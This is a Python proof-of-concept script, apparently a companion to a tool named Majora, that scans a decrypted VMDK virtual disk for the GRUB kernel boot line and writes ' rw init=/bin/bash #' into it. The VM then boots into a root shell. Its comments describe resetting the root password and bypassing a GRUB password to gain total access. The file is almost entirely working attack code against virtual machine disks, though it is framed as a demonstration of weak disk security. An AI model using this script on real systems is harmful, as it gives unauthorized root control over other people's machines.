# Note: In order to keep `majora.py` self-contained to a single file, we intentionally
# duplicate some of its code here. While this is not a great coding practice, it serves
# us well in "proof-of-concept" or "example" scripts.

############################################################
#
# Native imports
#
############################################################
import argparse
import os
import re
import sys


############################################################
#
# Python package imports
#
############################################################


############################################################
#
# "Constants"
#
############################################################
# Amount of bytes to read in a single read (when reading and searching
# large files, for example)
LARGE_FILE_READ_SIZE = (1 << 25)

# The maximum size of a regex to allowing matching against
# (which only makes sense in the context of this one-off proof-of-concept)
MAX_REGEX_MATCH_SIZE = (128)

# A tail used to reduce false-positive matches but not something we want included
# in the ovverall regex
LINUX_BOOTLOADER_FIND_REGEX_TAIL = b"ro"

# The regex to use when searching the disk for the bootloader string
# which will have the bootloader "hijack string" appended
LINUX_BOOTLOADER_FIND_REGEX = b"linux[ \t]+/boot/vmlinuz-\\d+\\.\\d+\\.\\d+-\\d+-generic root=UUID=\\w+-\\w+-\\w+-\\w+-\\w+ ro"

# The string which will be appended to the linux boot loader argument,
# as it plausibly exists in the disk's `/boot/grub/grub.cfg` file.
# Of course, while neither this file nor this string are guaranteed to
# exist in a given disk, it is a sufficient example for demonstrating
# one of many ways a particular system (especially a virtualized
# infrastructure-as-a-service (IaaS) system, such as a virtual machine)
# can be compromised
LINUX_BOOTLOADER_HIJACK_STRING = b" rw init=/bin/bash #"

############################################################
#
# Argparse helpers
#
############################################################
def validate_filepath_is_readable_and_writable(filepath: str):
    # Try and open the path as a readable and writable file, excepting any
    # exceptions and instead raising argparse exceptions, if needed
    try:
        # Open the file to test the path
        with open(filepath, "r+") as f:
            # On success, no action is needed
            pass

    # On failure to open the filepath as readale and writable, we must raise
    # a detailed-enough exception
    except Exception as e:
        raise argparse.ArgumentTypeError(
            "'{}' does not represent a valid path to a readable and writable file. "
            "Received '{}' upon attempting to open the file with read/write "
            "permissions.".format(filepath, e))

    return filepath


# Top level argument parsing helper
def handle_argparse():
    # Set up parser
    parser = argparse.ArgumentParser(
        description="Seize Bootloader: A proof-of-concept vulnerability used to demonstrate "
                    "the dangers of an unprotect system disk, where (assuming the disk represents "
                    "a linux target for the purposes of this proof-of-concept) we seize the bootloader "
                    "by replacing the linux boot command to `/bin/bash` within the disk itself. This "
                    "is one of many ways in which a lack of disk security (in this case, both confidentiality "
                    "and integrity) can be catastrophic. ")

    # Create necessary argument groups
    required_args = parser.add_argument_group(
        "Required arguments")
    optional_args = parser.add_argument_group(
        "Optional arguments")

    # Add required arguments
    required_args.add_argument("--disk_path",
        help="The path (absolute or relative) to the readable and writable\"*-flat.vmdk\" "
             "disk file. Note: This file is presumed to be decrypted; if it "
             "is still encrypted, use Majora to decrypt it.",
        type=validate_filepath_is_readable_and_writable,
        required=True)

    # Add optional arguments
    optional_args.add_argument("--verbose", "-v",
        help="Enable verbose message output",
        action="store_true",
        default=False)

    optional_args.add_argument("--dry_run", "-d",
        help="Search for \"seizable\" bootloader strings, but do not overwrite them",
        action="store_true",
        default=False)

    return parser


############################################################
#
# Utility functions
#
############################################################
# Print helper which allows a verbose flag to dictate when to print
# (or not to print) a "practically verbose" message
def print_verbose(args: argparse.Namespace, message: str):
    # If verbose is specified, print the message (otherwise,
    # do nothing)
    if args.verbose:
        print(message)


# Find tall instances of a regex within a (presumably large) file
def match_regex_in_large_file(filename: str, regex: str, start: int = 0):
    matching_indices = list()

    # Open the (presumably large) file and perform a "sliding window" search
    with open(filename, 'rb') as f:
        filesize = os.path.getsize(filename)
        print("Searching file '{}' of size '{}' for regex '{}'".format(
            filename, filesize, regex))

        # Allow searches from an offset
        if start > 0:
            f.seek(start)

        # Compute the minimum required overlap
        overlap = MAX_REGEX_MATCH_SIZE

        # Continue searching through the file
        while True:
            # "Slide the window"
            if (f.tell() >= overlap and f.tell() < filesize):
                f.seek(f.tell() - overlap)

            # Read from the file
            buffer = f.read(LARGE_FILE_READ_SIZE)

            # If there is data left in the file
            if 0 != len(buffer):
                match = re.search(regex, buffer)
                match_start = 0
                match_end = 0

                # Append all found indices
                while match:
                    # Grab relevant data
                    match_start = (match.span())[0]
                    match_end = (match.span())[1]
                    match_length = match_end - match_start

                    # Trim the buffer in preparation for a subsequent search
                    buffer = buffer[match_end:]

                    # Compute the "absolute" index into the orginally supplied file (intentionally strip the tail here)
                    absolute_index_start = (f.tell() - ((match_end + len(buffer)) - match_start))
                    absolute_index_end = absolute_index_start + match_length - len(LINUX_BOOTLOADER_FIND_REGEX_TAIL)
                    print("Found match spanning absolute indices '{}, {}'".format(absolute_index_start, absolute_index_end))

                    # Add relevant indices to our list as touples, with the
                    # absolute start/end indices present in each touple
                    matching_indices.append((absolute_index_start, absolute_index_end))

                    # If there is data left in the file, perform another search
                    match = None
                    if 0 != len(buffer):
                        match = re.search(regex, buffer)

            # Otherwise, we are done searching
            else:
                break

    # Return
    return matching_indices


############################################################
#
# "Main" helper functions
#
############################################################
# Based on parsed arguments, seize the bootloader
def seize_bootloader(args: argparse.Namespace):
    end_index = -1
    retval = -1
    start_index = -1
    top_level_archives = list()

    print_verbose(args, "Attempting to seize bootloader of linux disk '{}'...".format(
        args.disk_path))

    # Regex find `linux   /boot/vmlinuz-6.11.0-17-generic root=UUID=4424f686-7032-4b43-83fb-670035ddc845`
    # and replace with `linux   /boot/vmlinuz-6.11.0-17-generic root=UUID=4424f686-7032-4b43-83fb-670035ddc845 rw init=/bin/bash #`
    matching_indices = match_regex_in_large_file(args.disk_path, LINUX_BOOTLOADER_FIND_REGEX, 0)
    print_verbose(args, "Located seizable indices at '{}' within linux disk '{}'...".format(
        matching_indices,
        args.disk_path))

    # Prepare to seize bootloader strings
    with open(args.disk_path, "rb+") as f:
       # Iterate all plausible bootloader strings and append our hijack string to our disk file
        for indices_tuple in matching_indices:
            (start_index, end_index) = indices_tuple

            # Seek to the hijack location and print the initial state
            f.seek(end_index)
            print_verbose(args, "Before appending hijack string to disk file at offset '{}': '{}'".format(
                    end_index, f.read(128)))

            # If `--dry_run` was not specified, overwrite the existing disk file as appropriate
            if not args.dry_run:
                print("Appending hijack string to disk file at offset '{}'...".format(
                    end_index))
                f.seek(end_index)
                f.write(LINUX_BOOTLOADER_HIJACK_STRING)

            # Seek to the hijack location and print the final state
            # (after overwriting, a user will boot into a root shell from the disk file, where
            # they can change the root password via `passwd root`, regenerate the
            # overwritten grub config (via `update-grub`), and reboot the system, gaining
            # total access (of course, one may have been able to just modify grub settings
            # at boot time, but this same method could bypass a grub password, so the
            # demonstration still stands)
            f.seek(end_index)
            print_verbose(args, "After appending hijack string to disk file at offset '{}': '{}'".format(
                    end_index, f.read(128)))

    return retval

############################################################
#
# Main
#
############################################################
def main():
    retval = -1

    # Handle argument parsing and grab user inputs
    parser = handle_argparse()
    args = parser.parse_args()

    # Upload a file
    retval = seize_bootloader(args)

    return retval


if __name__ == "__main__":
    retval = main()

    sys.exit(retval)
